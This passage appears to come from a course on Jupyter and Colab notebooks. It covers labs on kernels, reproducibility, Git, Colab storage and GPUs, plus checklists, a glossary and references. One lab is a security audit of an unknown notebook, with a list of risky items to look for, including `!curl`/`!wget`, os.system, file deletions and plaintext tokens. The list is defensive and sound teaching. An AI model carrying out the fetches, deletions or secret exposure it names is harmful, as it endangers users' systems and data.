monthly = (
    sales.assign(month=sales["date"].dt.to_period("M"))
    .groupby("month", as_index=False)["amount"]
    .sum()
)
monthly.head()
```

## 49.7 Export

```python
monthly.to_csv(RESULTS_DIR / "monthly.csv", index=False)
```

## 49.8 Conclusion

A Markdown cell explains what the results actually show, including the limitations of the analysis.

---

# 50. Lab 1 — First Local Notebook

Objectives:

1. create `.venv`;
2. install JupyterLab;
3. run `jupyter lab`;
4. create a notebook;
5. execute Python;
6. add Markdown and formulas;
7. save and restart the kernel.

Verification:

```python
import sys
print(sys.executable)
```

---

# 51. Lab 2 — Create a Dedicated Kernel

Create two Python environments:

```text
.venv-data
.venv-ml
```

Install `ipykernel` in each with distinct names, then observe the result of:

```python
import sys
print(sys.executable)
```

Understand that a notebook does not "contain" its Python environment.

---

# 52. Lab 3 — Hidden State

Deliberately create a notebook whose output changes based on execution order.

Then:

1. identify the hidden state;
2. refactor;
3. run Restart + Run All;
4. verify deterministic execution.

---

# 53. Lab 4 — Data Analysis

With pandas:

1. load a CSV;
2. inspect data types;
3. handle missing values;
4. produce an aggregation;
5. create a plot;
6. export the result;
7. document assumptions.

See [[Pandas]].

---

# 54. Lab 5 — Git and Notebook

1. create a Git repository;
2. add a notebook;
3. execute a cell creating a large output;
4. observe the diff;
5. install `nbdime`;
6. clean outputs;
7. compare diffs.

---

# 55. Lab 6 — Automated Notebook

Create an analysis notebook and run it without an interface:

```bash
jupyter nbconvert \
  --execute \
  --to notebook \
  --output build/report.ipynb \
  notebooks/report.ipynb
```

The lab is successful only if the notebook runs from a fresh kernel.

---

# 56. Lab 7 — Colab and Ephemeral Storage

In Colab:

1. create `/content/demo.txt`;
2. mount Drive;
3. copy a version to Drive;
4. restart/delete the runtime;
5. compare what persists.

Goal: understand the separation **notebook / VM / persistent storage**.

---

# 57. Lab 8 — Colab GPU

1. request a GPU runtime;
2. run `nvidia-smi`;
3. verify `torch.cuda.is_available()`;
4. create a CPU tensor;
5. create a GPU tensor;
6. measure matrix multiplication;
7. switch back to CPU if no GPU is actually needed.

---

# 58. Lab 9 — Resume After Interruption

Create a fake training loop of 100 steps.

Every 10 steps:

- save a checkpoint;
- write the step number;
- enable resuming after restart.

Goal: design Colab training runs that can resume after a session is interrupted.

---

# 59. Lab 10 — Notebook Security Audit

Take an unknown notebook and search for:

- `!curl` / `!wget`;
- `subprocess`;
- `os.system`;
- file deletions;
- network access;
- plaintext tokens;
- deserialization;
- package installation;
- HTML/JavaScript;
- paths to private data.

Do not execute the notebook before review.

---

# 60. Lab 11 — Jupytext

Install:

```bash
python -m pip install jupytext
```

Create a paired notebook with a text file and observe:

- quality of Git diff;
- synchronization;
- advantages and limitations.

---

# 61. Lab 12 — Final Project

Build a small data science project with:

```text
project/
├── pyproject.toml
├── README.md
├── data/
├── notebooks/
│   ├── 01-exploration.ipynb
│   └── 02-report.ipynb
├── src/
│   └── project/
│       ├── __init__.py
│       └── analysis.py
├── tests/
│   └── test_analysis.py
└── results/
```

Constraints:

- reproducible environment;
- no secrets;
- notebook executable from top to bottom;
- business code tested in `src/`;
- results exported;
- clean Git;
- README explaining how to reproduce the analysis;
- optional Colab version allowing execution of the demonstration.

---

# 62. Jupyter Checklist

Before publishing a notebook:

```text
[ ] Le kernel correct est utilisé
[ ] Les dépendances sont documentées
[ ] Restart + Run All fonctionne
[ ] Les cellules suivent un ordre logique
[ ] Les données sources sont identifiées
[ ] Les sorties énormes sont supprimées
[ ] Aucun secret n'est présent
[ ] Les résultats importants sont exportés
[ ] Le code réutilisable est extrait dans des modules
[ ] Les fonctions importantes sont testées
[ ] Les chemins ne dépendent pas d'une machine personnelle
[ ] Le notebook ne suppose pas un état antérieur du kernel
```

# 63. Colab Checklist

```text
[ ] Le notebook reconstruit ses dépendances
[ ] Les fichiers importants sont stockés hors de /content
[ ] Les checkpoints sont réguliers
[ ] Le matériel est détecté au runtime
[ ] Aucun type de GPU précis n'est supposé
[ ] Le code fonctionne sans GPU lorsqu'il n'en a pas besoin
[ ] Drive n'est pas utilisé comme disque de training intensif
[ ] Les secrets utilisent un mécanisme dédié
[ ] Le notebook respecte les règles d'utilisation Colab
[ ] Une interruption de session n'entraîne pas la perte du projet
```

---

# 64. Glossary

**Cell**
Unit of content in a notebook.

**Kernel**
Process executing code.

**Frontend**
User interface interacting with the kernel.

**Jupyter Server**
Server managing files, sessions, and kernels.

**IPython**
Interactive Python environment used by the Python kernel.

**IPykernel**
Official Python kernel of the Jupyter ecosystem.

**Kernel spec**
Description enabling Jupyter to start a kernel.

**Magic command**
IPython command typically starting with `%` or `%%`.

**Colab Runtime**
Virtual machine/distant computation process associated with a Colab session.

**Notebook trust**
Jupyter mechanism limiting display/automatic execution of untrusted active outputs.

**nbconvert**
Tool for converting and executing notebooks.

**Jupytext**
Tool enabling notebooks to be represented/synchronized as text files.

**nbdime**
Diff and merge tools adapted for notebooks.

---

# 65. Key Points to Remember

1. **The `.ipynb` file is not the kernel.**
2. **The kernel maintains an in-memory state.**
3. **A reproducible notebook must function after Restart + Run All.**
4. **`%pip` is preferable to `!pip` in an IPython notebook.**
5. **`%cd` changes the kernel's working directory; `!cd` does not persist.**
6. **Stable code should gradually move out of the notebook into testable modules.**
7. **An unknown notebook is unknown code: do not execute it blindly.**
8. **Local storage in Colab is ephemeral.**
9. **GPU/TPU and Colab limits are dynamic and not guaranteed.**
10. **Drive is a convenient persistent storage, not a high-performance local disk.**
11. **Git and notebooks require specific practices to maintain readable diffs.**
12. **The notebook is excellent for exploration and explanation; it should not become the default architecture for an application by default.**

---

# 66. Official References

## Jupyter

- Project Jupyter: <https://jupyter.org/>
- Jupyter Notebook: <https://jupyter-notebook.readthedocs.io/>
- JupyterLab: <https://jupyterlab.readthedocs.io/>
- Jupyter Server: <https://jupyter-server.readthedocs.io/>
- IPython: <https://ipython.readthedocs.io/>
- nbformat: <https://nbformat.readthedocs.io/>
- nbconvert: <https://nbconvert.readthedocs.io/>

## Google Colab

- Colab: <https://colab.research.google.com/>
- Colab FAQ: <https://research.google.com/colaboratory/faq.html>
- Colab runtime versions: <https://research.google.com/colaboratory/runtime-version-faq.html>

## Related Courses

- [[Python]]
- [[Numpy]]
- [[Pandas]]
- [[Pytorch]]
- [[git]]
- [[Markdown]]
- [[Visual studio code]]
- [[Règlement Général sur la Protection des Données (RGPD)]]
